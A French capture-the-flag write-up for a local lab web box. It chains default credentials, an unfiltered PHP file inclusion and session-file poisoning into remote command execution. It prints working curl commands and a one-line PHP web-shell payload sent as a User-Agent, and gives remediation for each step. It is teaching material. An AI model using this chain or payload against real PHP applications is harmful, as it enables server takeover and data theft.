# Writeup — carthago-boot2root (challenge4)

Difficulté : Moyen • Topics : Broken Authentication → LFI → Session Management → RCE
URL : http://localhost:8004 • Flag : `UNIALONE{lfi_sess_p01s0n_b0ot_2a6b}`

## Vue d'ensemble

Chaîne : **compte technique par défaut jamais supprimé** (documenté dans
`/docs/README.txt`) → **LFI brute** sur `panel.php?page=` → **empoisonnement du
fichier de session PHP** (l'User-Agent est stocké en session) → **exécution de
commande** (include du fichier de session) → flag dans l'environnement.

---

## Étape 1 — Broken Authentication : compte technique par défaut

Recon : `http://localhost:8004/docs/` (listing activé) → `README.txt` :

```
Compte technique cree automatiquement lors du boot :
      identifiant : maintenance
      mot de passe : Maintenance#2024
   (NOTE ticket #77 : ce compte doit etre supprime apres le boot — non fait)
```

Connexion :

```bash
curl -s -c jar -X POST http://localhost:8004/index.php \
  -d "u=maintenance&p=Maintenance%232024" -i | grep -i set-cookie
# set-cookie: PHPSESSID=<SESSIONID>; path=/
```

**Pourquoi ça marche** : secret par défaut documenté, jamais pivoté.
**Remédiation** : rotation obligatoire des secrets initiaux, suppression des
comptes techniques après usage, scan des creds par défaut.

## Étape 2 — LFI : inclusion sans restriction

`panel.php` inclut le paramètre `page` **tel quel** :

```php
$page = $_GET['page'] ?? 'pages/home.php';
include $page;
```

Aucune allow-list, aucun filtre `../`. Vérification basique :

```bash
curl -s -b jar "http://localhost:8004/panel.php?page=pages/notes.php" | head -5
```

Le paramètre accepte tout chemin local. On garde le navigateur : la session
(`PHPSESSID`) est le pont vers l'étape suivante.

## Étape 3 — Session Management : empoisonnement du fichier de session

Le panneau journalise l'User-Agent **dans la session** :

```php
$_SESSION['last_ua'] = $_SERVER['HTTP_USER_AGENT'] ?? '';
```

PHP sérialise la session dans `/tmp/sess_<PHPSESSID>`. Le contenu stocké ressemble à :

```
user|s:11:"maintenance";role|s:4:"tech";last_ua|s:27:"<?php system($_GET['c']); ?>";
```

Envoi du poison (l'User-Agent devient du PHP sérialisé) :

```bash
UA='<?php system($_GET["c"]); ?>'
curl -s -b jar -A "$UA" "http://localhost:8004/panel.php?page=pages/home.php" -o /dev/null
```

Puis inclusion du **fichier de session** via la LFI : en dehors des balises
`<?php ?>`, le contenu sérialisé est traité comme du HTML (sortie texte) et le
code injecté **s'exécute** :

```bash
curl -s -b jar "http://localhost:8004/panel.php?page=/tmp/sess_<SESSIONID>&c=id"
# last_ua|s:27:" uid=33(www-data) gid=33(www-data) groups=33(www-data) ...
```

> **Note importante** : le panneau écrase `last_ua` avec l'User-Agent de chaque
> requête. Après l'inclusion, la session est réécrite « propre ». Pour chaque
> nouvelle commande, il faut donc **ré-empoisonner** (requete avec l'UA malveillant)
> puis inclure le fichier de session immédiatement après.

**Pourquoi ça marche** : données contrôlées par l'utilisateur (UA) stockées
dans un fichier ultérieurement inclus comme code PHP.
**Remédiation** : ne jamais inclure un chemin contrôlé par l'utilisateur
(allow-list), ne pas stocker d'entrées utilisateur brutes en session,
`open_basedir` (ici il borne l'impact au webroot + /tmp).

## Étape 4 — RCE : lecture du flag dans l'environnement

Ré-empoisonner puis exécuter `env` immédiatement (cf. note ci-dessus) :

```bash
curl -s -b jar -A "$UA" "http://localhost:8004/panel.php?page=pages/home.php" -o /dev/null
curl -s -b jar "http://localhost:8004/panel.php?page=/tmp/sess_<SESSIONID>&c=env" \
  | grep Unialone
```

```
UNIALONE{lfi_sess_p01s0n_b0ot_2a6b}
```

**Pourquoi ça marche** : `system()` exécute la commande fournie.
**Remédiation** : jamais de fonction d'exécution avec entrée utilisateur ;
si inévitable, `escapeshellarg` + allow-list de commandes, conteneur non-privilégié.

## Flag

```
UNIALONE{lfi_sess_p01s0n_b0ot_2a6b}
```

Emplacement : variable d'environnement `FLAG` du conteneur `web`
(docker-compose.yml), également dans `flag.txt` à la racine du challenge.
(`open_basedir` empêche volontairement de l'atteindre via LFI pur.)

## Récapitulatif remédiation

| Vuln | Cause racine | Fix |
|---|---|---|
| Creds par défaut | secret jamais pivoté | rotation, suppression compte technique |
| LFI | include non contrôlé | allow-list stricte + basename |
| Session poison | UA brut stocké + include de /tmp |échapper/valider les données de session |
| RCE | system() sur entrée utilisateur | suppression de l'exécution, sandbox |
